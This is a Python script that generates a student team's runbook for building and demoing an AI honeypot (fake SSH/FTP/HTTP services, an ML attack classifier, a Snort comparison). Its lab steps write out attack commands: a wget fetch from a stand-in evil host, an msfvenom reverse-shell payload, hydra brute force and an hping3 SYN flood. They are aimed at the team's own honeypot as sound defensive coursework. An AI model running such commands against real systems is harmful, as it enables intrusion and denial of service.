# Generates AI_Honeypot_Team_Runbook.docx — the single step-by-step execution guide.
import os
from docx import Document
from docx.shared import Pt, RGBColor, Inches
from docx.enum.text import WD_ALIGN_PARAGRAPH

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
OUT = os.path.join(ROOT, "AI_Honeypot_Team_Runbook.docx")

doc = Document()

# ---------- styling helpers ----------
def h1(t): doc.add_heading(t, level=1)
def h2(t): doc.add_heading(t, level=2)
def h3(t): doc.add_heading(t, level=3)
def p(t, bold=False, italic=False):
    par = doc.add_paragraph()
    r = par.add_run(t)
    r.bold = bold
    r.italic = italic
    return par
def step(t):
    return doc.add_paragraph(t, style="List Number")
def cmd(t):
    par = doc.add_paragraph()
    r = par.add_run(t)
    r.font.name = "Consolas"
    r.font.size = Pt(9.5)
    par.paragraph_format.left_indent = Inches(0.4)
    return par
def note(t):
    par = doc.add_paragraph()
    r = par.add_run("NOTE: " + t)
    r.italic = True
    r.font.color.rgb = RGBColor(0x80, 0x50, 0x00)
    return par
def warn(t):
    par = doc.add_paragraph()
    r = par.add_run("IMPORTANT: " + t)
    r.bold = True
    r.font.color.rgb = RGBColor(0xB0, 0x00, 0x00)
    return par
def bullet(t):
    return doc.add_paragraph(t, style="List Bullet")
def table(rows, widths=None):
    tb = doc.add_table(rows=len(rows), cols=len(rows[0]))
    tb.style = "Light Grid Accent 1"
    for i, row in enumerate(rows):
        for j, cell in enumerate(row):
            tb.rows[i].cells[j].text = str(cell)
            if i == 0:
                for r in tb.rows[i].cells[j].paragraphs[0].runs:
                    r.bold = True
    return tb

# ================= TITLE =================
ti = doc.add_paragraph()
ti.alignment = WD_ALIGN_PARAGRAPH.CENTER
r = ti.add_run("AI Honeypot — Complete Team Runbook")
r.bold = True
r.font.size = Pt(22)
s = doc.add_paragraph()
s.alignment = WD_ALIGN_PARAGRAPH.CENTER
r = s.add_run("Every step from zero to demo day — follow IN ORDER, one member at a time per phase")
r.font.size = Pt(12)
doc.add_paragraph()

p("Team: Adham Sobhy (Honeypot) · Mohamed Maged (Attacks/Wild) · Yassin Sameh (ML) · Youssef (Platform/Docs)", bold=True)
p("Project folder:  Computer Security Project\\ai_honeypot")
p("Ports used: SSH = 2222 · FTP = 2121 · HTTP = 8080 · Dashboard = 5000")
p("Rule of the runbook: each PART must be finished and VERIFIED before the next part starts. "
  "Every step has a check — do not skip the checks.")

# ================= STEP 0 =================
h1("STEP 0 — One-time setup (EVERYONE does this first, together)")

h2("0.1 Install prerequisites (once per machine)")
step("Install Python 3.11+ from python.org — tick 'Add python.exe to PATH' during install.")
step("Install Git for Windows from git-scm.com (accept all defaults).")
step("Open PowerShell (Win+X → Terminal, or search 'PowerShell').")
cmd("python --version")
note("must print Python 3.11 or newer. If 'python' is not recognized, reinstall with the PATH box ticked.")
cmd("git --version")

h2("0.2 Get the project onto each machine")
step("Easiest: copy the whole 'Computer Security Project' folder to a USB / shared drive / zip it and send it.")
step("Or if the repo is on GitHub:")
cmd("git clone <repo-url>")
step("Open PowerShell and go to the project folder:")
cmd("cd \"C:\\Users\\<your-name>\\Downloads\\Computer Security Project\\ai_honeypot\"")
warn("Every command in this guide runs from inside ai_honeypot unless stated otherwise.")

h2("0.3 Install Python dependencies")
step("Still in ai_honeypot, run:")
cmd("pip install -r requirements.txt")
note("first run takes a few minutes — downloads ~20 packages (flask, paramiko, scikit-learn, customtkinter...)")
step("Verify install worked:")
cmd("python -c \"import flask, paramiko, sklearn, customtkinter; print('OK')\"")
note("must print OK. If it errors, re-run pip install and read the error.")

h2("0.4 Verify the model exists")
cmd("dir artifacts\\model.joblib")
note("must show model.joblib (~a few MB). If missing, Yassin runs Part 3 step 3.1 first.")

h2("0.5 Group check — everyone does this together")
step("One person starts the console:")
cmd("python gui.py")
note("a dark window 'AI Honeypot Console' opens. Everyone should see it (screen-share or gather around).")
step("Tick SSH + FTP + HTTP, switch Advanced mode ON, press START.")
step("Status bar must show:  Live · SSH:2222 · FTP:2121 · HTTP:8080 + dashboard")
step("Open browser → http://localhost:5000 — dashboard loads.")
step("Press STOP, close the window. Everyone now knows the app launches.")

# ================= PART 1 — ADHAM =================
h1("PART 1 — ADHAM: Honeypot Developer (do this FIRST — everyone waits)")
p("Goal: all three fake services run reliably and log every session. Your tasks: A1–A8.", italic=True)

h2("1.1 Launch the honeypot")
step("Open PowerShell → cd to ai_honeypot → run:")
cmd("python gui.py")
step("In the console window: tick ALL THREE services (SSH, FTP, HTTP).")
step("Switch 'Advanced mode' ON (adds dashboard + auto-response).")
step("Press START. Wait until status shows 'Live · SSH:2222 · FTP:2121 · HTTP:8080 + dashboard'.")
step("LEAVE THE WINDOW OPEN — the services run inside it. Minimize, don't close.")

h2("1.2 Verify SSH works — manual test")
step("Open a SECOND PowerShell window (do not close the GUI).")
cmd("ssh -p 2222 admin@127.0.0.1")
note("Windows may ask 'Are you sure you want to continue connecting?' → type yes → Enter.")
step("Password prompt appears. Type any wrong password, press Enter. Do it 2 times.")
note("you will see 'Permission denied' twice — that is NORMAL, the honeypot counts attempts.")
step("On the 3rd try type ANY password → you get a fake shell prompt like 'admin@srv-prod-01:~$'.")
p("Inside the fake shell, type each of these and press Enter:", bold=True)
cmd("whoami")
cmd("ls -la")
cmd("cat /etc/passwd")
cmd("uname -a")
cmd("wget http://evil.example/bot.sh")
cmd("exit")
step("Back in PowerShell you should see 'Connection to 127.0.0.1 closed.'")
step("VERIFY in a third PowerShell:")
cmd("cd \"C:\\Users\\<your-name>\\Downloads\\Computer Security Project\\ai_honeypot\"")
cmd("type data\\logs\\sessions.jsonl")
note("the file must contain a record with your IP 127.0.0.1, the passwords you tried, your commands, and a 'payload' flag for the wget.")
cmd("dir data\\quarantine")
note("bot.sh (or similar) must be saved there — that is the payload capture working.")

h2("1.3 Verify FTP works")
step("Still in the second PowerShell:")
cmd("python -c \"import ftplib; f=ftplib.FTP(); f.connect('127.0.0.1',2121); print(f.getwelcome()); f.quit()\"")
note("prints the fake FTP banner e.g. '220 FTP server ready'.")
step("Now log in and list files:")
cmd("python -c \"import ftplib; f=ftplib.FTP(); f.connect('127.0.0.1',2121); f.login('admin','password'); print(f.nlst()); f.quit()\"")
note("must print a fake file listing — proves USER/PASS + LIST work.")

h2("1.4 Verify HTTP works")
step("Open browser → http://localhost:8080")
note("a fake CMS page loads.")
step("Try the login form with any username/password → submit.")
step("Browse around: try http://localhost:8080/admin and http://localhost:8080/.env")
note("404/403 pages are intentional — they log directory-busting attempts.")
step("VERIFY:")
cmd("type data\\logs\\sessions.jsonl")
note("new records appear for your HTTP requests — check after ~15 seconds (HTTP sessions flush on idle).")

h2("1.5 Verify the ML verdicts appear")
step("Look at the GUI feed panel — new sessions appear with labels like [recon], [brute_force_ssh].")
step("Open http://localhost:5000 — dashboard shows the same sessions with confidence + ATT&CK tag.")
step("Check actions fired:")
cmd("type data\\response_actions.jsonl")
note("verdicts + actions (tarpit, ioc-export...) are recorded here.")

h2("1.6 Run the automated attack buttons (sanity check)")
step("In the GUI window press each attack button once: Recon → Dir scan → Brute force → Slowloris.")
note("if a button is greyed out, that service isn't ticked — go back to 1.1.")
step("Watch the feed — each attack should produce a session with the CORRECT verdict.")
step("Press ⚡ Wave — fires all enabled attacks at once.")
step("VERIFY all verdicts:")
cmd("python full_test.py")
note("prints a table — expect 6/6 attacks classified correctly (takes ~1-2 min).")

h2("1.7 Run the unit tests")
cmd("python -m pytest tests/ -q")
note("expect '19 passed'. If any fail, fix before moving on — screenshot the failure.")

h2("1.8 Adham's remaining hardening (A8) — while others work")
step("Realism pass: open honeypot\\ssh_server.py, ftp_server.py, http_server.py — check banners/error messages look like a real server, not 'fake'.")
step("Edge cases already fixed — re-verify after ANY change you make:")
cmd("ssh -p 2222 admin@127.0.0.1")
note("slow typing test: take >30 seconds between password attempts — must NOT disconnect (fixed bug).")
note("exec mode test: ssh -p 2222 admin@127.0.0.1 \"uname -a\"  → prints kernel string, exits cleanly.")
step("When Maged attacks from Kali (Part 2), WATCH the GUI — if a service crashes, fix it and re-run pytest.")

h2("1.9 Adham — PART 1 COMPLETE when:")
bullet("All 3 services stay up for 10+ minutes without crashes")
bullet("SSH manual login works end-to-end (shell + payload quarantine)")
bullet("FTP login+LIST works · HTTP login+pages work")
bullet("full_test.py shows 6/6 correct verdicts · pytest 19/19")
bullet("YOU can explain every file in honeypot\\ without reading it")
p("THEN: tell Maged 'go'. Adham stays reachable — services must stay RUNNING during Part 2.")

# ================= PART 2 — MAGED =================
h1("PART 2 — MAGED: Attack & Wild-Data Engineer")
p("Goal: attack the honeypot with REAL tools (Kali), capture pcaps, and run the Snort comparison — all inside your VMs, zero cost.", italic=True)
p("Prerequisite: Part 1 verified — Adham's services are RUNNING and he stays available.", bold=True)

h2("2.1 Set up the lab network (M1)")
p("Two options — pick ONE:")
h3("Option A — VirtualBox lab network (like the course labs)")
step("Open VirtualBox → select the Kali VM → Settings → Network.")
step("Adapter 1: enable, 'Internal Network', name: lab")
step("Do the same for the VM running the honeypot (or your main machine if the honeypot runs there).")
step("Power on both VMs. In Kali open a terminal (Ctrl+Alt+T inside the VM window).")
cmd("ip a")
note("find your Kali IP, e.g. 192.168.56.10 — write down BOTH IPs.")
cmd("ping <HONEYPOT_VM_IP> -c 4")
note("must reply — network works.")
h3("Option B — honeypot on your Windows host (simpler)")
step("Keep the GUI running on Windows (Part 1).")
step("In Kali (bridged or NAT network): target = your Windows PC's IP.")
cmd("ip route | grep default")
note("on Windows run 'ipconfig' — use the IPv4 of your active adapter as <HONEYPOT_IP>.")
note("Services listen on 2222/2121/8080 — no port remap needed.")

h2("2.2 Recon attacks (M2)")
p("In Kali terminal, replace <HONEYPOT_IP> with the real IP:")
cmd("nmap -sV -p 2222,2121,8080 <HONEYPOT_IP>")
cmd("nmap -sS -p- --min-rate 2000 <HONEYPOT_IP>")
cmd("gobuster dir -u http://<HONEYPOT_IP>:8080 -w /usr/share/wordlists/dirb/common.txt -t 20")
cmd("nikto -h http://<HONEYPOT_IP>:8080")
note("if gobuster/nikto missing: sudo apt update && sudo apt install -y gobuster nikto")
step("VERIFY on the honeypot machine: GUI feed shows recon/web_recon sessions; check:")
cmd("type data\\logs\\sessions.jsonl")

h2("2.3 Brute-force attacks (M3)")
cmd("hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -s 2222 ssh://<HONEYPOT_IP>")
note("rockyou may need: sudo gzip -d /usr/share/wordlists/rockyou.txt.gz  — or use a small custom list.")
cmd("hydra -l admin -P /usr/share/wordlists/rockyou.txt -t 4 -s 2121 ftp://<HONEYPOT_IP>")
step("HTTP brute — open Burp Suite → proxy → Intruder on http://<HONEYPOT_IP>:8080/login")
note("OR simpler: run the GUI 'Brute force' button while Kali does its own — both count.")
step("VERIFY: feed shows brute_force_ssh / brute_force_ftp / brute_force_http verdicts.")

h2("2.4 Malware delivery (M4)")
cmd("msfvenom -p linux/x64/shell_reverse_tcp LHOST=<KALI_IP> LPORT=4444 -f elf > /tmp/payload")
note("Kali IP = the attacker machine. We don't need a real shell — the DOWNLOAD attempt is what's logged.")
step("Host it briefly (python3 -m http.server 8000 in /tmp) then inside an SSH honeypot session run:")
cmd("wget http://<KALI_IP>:8000/payload")
note("or via HTTP upload form if present. The honeypot QUARANTINES it — check data\\quarantine on the honeypot machine.")
step("VERIFY: malware_delivery verdict + file in data\\quarantine with sha256.")

h2("2.5 DoS scenario (M5) — SHORT bursts only")
cmd("python3 /path/to/attacks/slowloris.py <HONEYPOT_IP> 8080 &")
cmd("sudo hping3 -S -p 8080 --flood --rand-source -i u1 <HONEYPOT_IP>")
note("run hping3 for 30–60 seconds MAX then Ctrl+C. This is a controlled lab test, not an attack on anyone else.")
step("VERIFY: dos_attempt verdict + a rule appears in data\\blocklist.txt + rate-limit action logged.")

h2("2.6 Human + benign traffic (M6)")
step("Manual SSH: ssh -p 2222 admin@<HONEYPOT_IP> — type passwords SLOWLY like a human, get in, run a few normal commands (ls, pwd, exit).")
step("A couple of normal HTTP page views in the browser.")
note("these become the human_intruder/benign contrast classes — realism matters.")

h2("2.7 PCAP capture + Snort (M8) — do DURING 2.2–2.5")
p("While attacking, capture everything. On KALI:")
cmd("sudo tcpdump -i eth0 -w ~/honeypot_attacks.pcap host <HONEYPOT_IP> and (tcp port 2222 or tcp port 2121 or tcp port 8080)")
note("start this BEFORE the attacks, Ctrl+C after. Copy snort/rules.rules from the repo to Kali first.")
step("Run our signature rules on the capture:")
cmd("sudo snort -r ~/honeypot_attacks.pcap -c rules.rules -A console")
note("if snort missing: sudo apt install -y snort")
step("Save the alert output:")
cmd("sudo snort -r ~/honeypot_attacks.pcap -c rules.rules -l ~/snort_out")
cmd("cat ~/snort_out/alert")
note("DELIVERABLE: count alerts per SID — each SID maps to an attack class. This table goes in the report (signature-vs-ML comparison).")
step("Copy the pcap + alert log back into the repo: data\\pcaps\\ on the honeypot machine.")

h2("2.8 VPS wild arm (M7) — OPTIONAL STRETCH, only if the team wants real internet data")
p("SKIP THIS unless someone can pay a few euros for a cheap VPS. The project is COMPLETE without it — "
  "the report already documents the simulated wild arm honestly. If you do it: full guide in "
  "ai_honeypot\\deploy\\VPS_WILD.md.", italic=True)
p("Summary if attempted: rent cheapest Ubuntu 22.04/24.04 VPS → scp ai_honeypot up → "
  "pip install -r requirements.txt → keep ports 2222/2121/8080 (no sshd conflict) → "
  "ufw allow those ports → nohup python run_demo.py up → collect ~24-48h → pull data/logs back → "
  "destroy VPS. Low-interaction only, llm.enabled stays false.")

h2("2.9 Maged — PART 2 COMPLETE when:")
bullet("Kali attacks done + pcaps + Snort alert counts recorded")
bullet("VPS wild arm OPTIONAL — skip unless someone volunteers a paid VPS")
bullet("YOU can demo: 'we attacked it with real tools — here's hydra/nmap output vs. the ML verdict'")

# ================= PART 3 — YASSIN =================
h1("PART 3 — YASSIN: Machine Learning")
p("Goal: prove the classifier works on real sessions — not just synthetic data.", italic=True)
p("Prerequisite: Part 1 verified. Your training data already exists in data\\logs\\ — Maged's attacks ADD real-tool sessions to it.", bold=True)

h2("3.1 Train / verify the model")
cmd("cd \"C:\\Users\\<your-name>\\Downloads\\Computer Security Project\\ai_honeypot\"")
cmd("python -m ml.train")
note("rebuilds artifacts\\model.joblib + metrics.json. Expect ~9 classes, macro-F1 ~0.93.")
step("Check results:")
cmd("type artifacts\\metrics.json")
note("key numbers: test_f1_macro, test_accuracy, per_class_f1, ablation_no_keystroke.")

h2("3.2 Run the notebooks (report figures)")
cmd("jupyter notebook ml\\notebooks\\01_eda.ipynb")
note("Execute all cells (Kernel → Restart & Run All). Repeat for 02_classification, 03_clustering, 04_anomaly, 05_attck_wild.")
bullet("01_eda — class balance, distributions")
bullet("02_classification — confusion matrix + per-class F1 (report figures)")
bullet("03_clustering — attacker profiles")
bullet("04_anomaly — Isolation Forest, held-out malware class")
bullet("05_attck_wild — ATT&CK tagging + wild-vs-lab eval")

h2("3.3 Prove the model is real (doctor-proof test)")
cmd("python -c \"from ml.predict import Predictor; p=Predictor('artifacts/model.joblib'); print(p.predict({'service':'ssh','duration_s':30,'credentials':[{'user':'root','pass':'x'}]*40,'commands':[{'cmd':'ls'}]}))\"")
note("prints a prediction like brute_force_ssh with confidence + SHAP reasons — a session NEVER seen before. Practice this demo.")
step("Also test live: with services running, fire a GUI attack → feed shows the verdict instantly.")

h2("3.4 The ablation study (already built — verify + understand it)")
cmd("python -c \"import json; m=json.load(open('artifacts/metrics.json')); print(m['ablation_no_keystroke'])\"")
note("retraining WITHOUT keystroke features gives macro-F1 ~0.9292 vs 0.9304 — delta +0.0012. Small on synthetic data = honest finding; frame it as 'behavioral features expected to matter more on real traffic'.")

h2("3.5 Wild-vs-lab eval (simulated wild set — the VPS arm is optional)")
step("Our wild set is data\\wild\\sessions.jsonl — simulated internet-style traffic already in the repo.")
cmd("python -m ml.train --wild data\\wild\\sessions.jsonl")
note("if the flag differs, check ml\\train.py --help for the exact wild-eval command.")
step("Update notebook 05 + report §12 with the results: prediction distribution on wild traffic, rule-agreement score, failure analysis.")
note("HONEST RESULT EXPECTED: wild accuracy < lab accuracy — that gap IS the finding. Write it up.")
step("IF the team later deploys a VPS and collects REAL wild sessions → rerun this step on that data and update §12.")

h2("3.6 Yassin — PART 3 COMPLETE when:")
bullet("model.joblib + metrics.json regenerated and consistent")
bullet("All 5 notebooks execute cleanly with figures saved")
bullet("You can demo the predict-on-unseen-session test from memory")
bullet("Wild eval done on simulated wild set, honestly documented (real VPS data only if team opts in)")
bullet("YOU can explain features.py, train.py, predict.py without notes")

# ================= PART 4 — YOUSSEF =================
h1("PART 4 — YOUSSEF: Platform, Integration & Delivery")
p("Goal: everything demonstrable, documented, and submittable. Your tasks: P1–P8.", italic=True)
p("Prerequisite: Parts 1–3 verified. You own ALL documents and the final polish.", bold=True)

h2("4.1 Verify the platform end-to-end")
cmd("python gui.py")
step("Tick all services → Advanced ON → START → fire each attack button → confirm verdicts in feed.")
step("Open http://localhost:5000 — dashboard shows label/confidence/SHAP/ATT&CK/actions per session.")
cmd("python run_demo.py demo")
note("scripted full demo — everything must work start-to-finish.")
cmd("python full_test.py")
note("expect 6/6 correct verdicts.")
cmd("python -m pytest tests/ -q")
note("expect 19 passed.")
step("Check response engine actions:")
cmd("type data\\response_actions.jsonl")
cmd("type data\\iocs.jsonl")
cmd("type data\\blocklist.txt")
note("after Slowloris: a block rule must appear in blocklist.txt.")

h2("4.2 Core vs Advanced mode (verify both)")
step("Advanced OFF (core mode): start services → fire an attack → verdict appears in feed but NO tarpit/block actions.")
step("Advanced ON: same attack → tarpit/ioc-export actions fire.")
note("both behaviors are by design — be ready to explain the difference.")

h2("4.3 Report final pass (P6) — AI_Honeypot_Technical_Report.docx")
p("The doc is generated by Extracted\\make_docs.py — edit THAT file then re-run it, or edit the docx directly. It reads live numbers from artifacts\\metrics.json.")
step("Insert screenshots (take them during 4.1): GUI feed with verdicts · dashboard · data\\quarantine folder · metrics.json · confusion matrix · SHAP plot.")
step("Add the Snort-vs-ML paragraph using Maged's alert counts:")
p("Skeleton: 'Signature detection (Snort) vs. behavioral ML on identical attack traffic. Snort produced X alerts across Y attack runs; our classifier labeled Z sessions. Where they disagree — low-and-slow brute force, novel paths — the ML catches what signatures miss.'", italic=True)
step("Update §12 wild results with Yassin's eval numbers (simulated wild set — or real VPS data if the team opted in).")
step("Verify references section is complete.")
step("NUMBERS AUDIT: every figure in the report must match artifacts\\metrics.json — grep the docx for old numbers like '0.85' thresholds vs. actual values.")

h2("4.4 Workload plan check (P-plan)")
step("Open AI_Honeypot_Workload_Plan.docx — confirm all 8 tasks per member are marked/covered.")

h2("4.5 Slides + rehearsal (P7) — AI_Honeypot_Final_Presentation.pptx")
p("Per-member split — each person presents their component:")
table([
    ["Slides", "Presenter", "Content"],
    ["Problem + architecture", "Adham", "why honeypots, system diagram"],
    ["Honeypot services", "Adham", "SSH/FTP/HTTP, fake shell, quarantine"],
    ["Attack engineering", "Maged", "Kali tools, lab net, pcaps, Snort (VPS optional)"],
    ["ML pipeline", "Yassin", "features, models, SHAP, clustering, anomaly, ATT&CK, results"],
    ["Platform + response", "Youssef", "dashboard, engine, console"],
    ["Live demo", "All", "runbook Part 5 below"],
    ["Results + limitations", "Yassin/Youssef", "metrics, wild eval, honest gaps"],
])
step("Run TWO full rehearsals with the actual demo — time each, practice handoffs between presenters.")

h2("4.6 Demo video (P8)")
step("Record ONE clean run (~5 min) with screen recorder (OBS / Xbox Game Bar Win+G / phone).")
p("Script: launch console → tick all → Advanced ON → START → Recon → SSH brute → Dir scan → HTTP brute → FTP brute → Slowloris → SSH manual login + payload → dashboard → metrics.json → STOP.", italic=True)
note("This is your backup if live demo fails AND report appendix material.")

h2("4.7 Repo polish (P8)")
step("Create AGENTS.md in ai_honeypot\\:")
cmd("pip install -r requirements.txt")
cmd("python gui.py            # desktop console")
cmd("python run_demo.py demo  # scripted demo")
cmd("python full_test.py      # verify all attacks")
step("Clean the folder:")
cmd("for /d %d in (*) do @if /i not \"%d\"==\"__pycache__\" echo %d")
note("delete: all __pycache__ folders, data\\tarpit.json, sessions_backup*, temp repro scripts, test logs. KEEP: code, artifacts\\model.joblib, docs, data\\pcaps\\, notebooks, data\\wild\\.")
step("Fresh-clone test: copy ai_honeypot to a temp folder → pip install → python gui.py → START → one attack works = repo is clean.")

h2("4.8 Youssef — PART 4 COMPLETE when:")
bullet("full_test 6/6 · pytest 19/19 · run_demo.py demo works end-to-end")
bullet("Report complete: screenshots in, Snort paragraph in, wild numbers in, references verified, metrics match")
bullet("Slides rehearsed twice with per-member split")
bullet("Video recorded · AGENTS.md written · repo clean")

# ================= PART 5 — DEMO DAY =================
h1("PART 5 — DEMO DAY RUNBOOK (whole team, follow exactly)")

h2("5.1 Pre-flight (5 min before presenting — YOUSSEF owns this)")
cmd("cd \"C:\\Users\\<your-name>\\Downloads\\Computer Security Project\\ai_honeypot\"")
cmd("del data\\tarpit.json")
warn("CRITICAL: tarpit.json flags 127.0.0.1 after repeated attacks → every response slows 1-8s → GUI feels laggy. Delete it before demo.")
step("Close PowerPoint/Word if they hold the docx/pptx files.")
step("Close ALL old python/console windows.")
cmd("python -m pytest tests/ -q")
note("optional confidence check — 19 passed.")

h2("5.2 Launch (Adham drives)")
cmd("python gui.py")
step("Tick SSH + FTP + HTTP → Advanced mode ON → START.")
step("Status must show: Live · SSH:2222 · FTP:2121 · HTTP:8080 + dashboard")
step("Open browser tab → http://localhost:5000 (leave it ready).")
step("Open second PowerShell window, leave it ready.")

h2("5.3 The demo — 10 minutes, in this order")
table([
    ["#", "Time", "Who", "Action", "Say"],
    ["1", "0:00", "Adham", "Point at service cards", "'Three fake services — operator picks which to expose'"],
    ["2", "0:30", "Adham", "Click Recon attack", "'port scan / banner grab — logged as recon'"],
    ["3", "1:00", "Maged", "Click SSH brute button", "'credential stuffing — 8 attempts captured'"],
    ["4", "1:30", "Maged", "Click Dir scan + HTTP brute", "'directory busting + login brute force'"],
    ["5", "2:00", "Maged", "Click FTP brute", "'FTP campaign aggregated into ONE session'"],
    ["6", "2:30", "Youssef", "Click Slowloris", "'DoS attempt → engine rate-limits + writes block rule'"],
    ["7", "3:00", "Adham", "PowerShell: ssh -p 2222 admin@127.0.0.1", "'now a REAL manual attack — wrong pass ×2, third gets in'"],
    ["8", "4:00", "Adham", "In shell: whoami, ls, wget payload, exit", "'every keystroke timed; payload quarantined'"],
    ["9", "5:00", "Yassin", "Show feed verdicts + dashboard row", "'each session scored live — label, confidence, SHAP reason, ATT&CK tag'"],
    ["10", "6:00", "Yassin", "Show metrics.json / notebook figures", "'macro-F1 0.93 on held-out data; ablation; wild-vs-lab eval'"],
    ["11", "7:00", "Maged", "Show Snort alerts + pcap", "'signature vs. ML on identical traffic — here's where each wins'"],
    ["12", "8:00", "Youssef", "Dashboard actions + report/video", "'verdicts trigger tarpit/block/IOC — full prevent-detect-respond loop'"],
    ["13", "9:00", "All", "Questions", "each member answers ONLY their component"],
], widths=[0.4, 0.6, 0.9, 2.6, 3.0])

h2("5.4 If something fails live")
bullet("Attack button → 'connection refused': that service isn't ticked → tick it, START again.")
bullet("SSH disconnects: retry — the 180s auth window is generous now.")
bullet("GUI laggy: tarpit.json wasn't deleted → STOP, del data\\tarpit.json, START.")
bullet("Verdict missing: HTTP sessions flush after ~15s idle — wait, or check data\\logs\\sessions.jsonl directly.")
bullet("ANYTHING ELSE: play the demo video (Youssef recorded it in 4.6) and keep presenting — the video IS the backup.")
bullet("Nuclear option: python run_demo.py demo runs the whole thing scripted.")

h2("5.5 Post-demo")
step("STOP the console. Copy data\\logs\\sessions.jsonl + data\\response_actions.jsonl somewhere safe (evidence!).")
step("If a VPS was deployed → pull logs → destroy VPS (Maged). Otherwise skip.")
step("Update report/workload doc with final numbers if anything changed.")

# ================= TROUBLESHOOTING =================
h1("APPENDIX — Troubleshooting")
table([
    ["Symptom", "Cause", "Fix"],
    ["'python' not recognized", "PATH not set", "reinstall Python with 'Add to PATH' ticked"],
    ["pip install fails", "network/typo", "re-run; check requirements.txt names"],
    ["GUI won't start", "missing dep or port busy", "pip install -r requirements.txt; check ports 2222/2121/8080/5000 free"],
    ["ssh connection refused", "SSH service not ticked", "tick SSH in console, START"],
    ["ssh disconnects during slow typing", "old bug — should be fixed", "pull latest code; auth window is 180s"],
    ["HTTP sessions missing", "15s flush delay", "wait 15s or check sessions.jsonl"],
    ["GUI laggy during demo", "tarpit.json flagged 127.0.0.1", "STOP → del data\\tarpit.json → START"],
    ["Attack button greyed out", "service not running", "tick that service, START"],
    ["model.joblib missing", "never trained", "python -m ml.train (Yassin, Part 3)"],
    ["dashboard blank", "not in Advanced mode", "Advanced ON → dashboard starts"],
    ["full_test fails a verdict", "class overlap (normal)", "confidence 42-68% is expected; check it's the RIGHT class"],
], widths=[1.8, 2.2, 3.0])

doc.save(OUT)
print("Saved:", OUT)
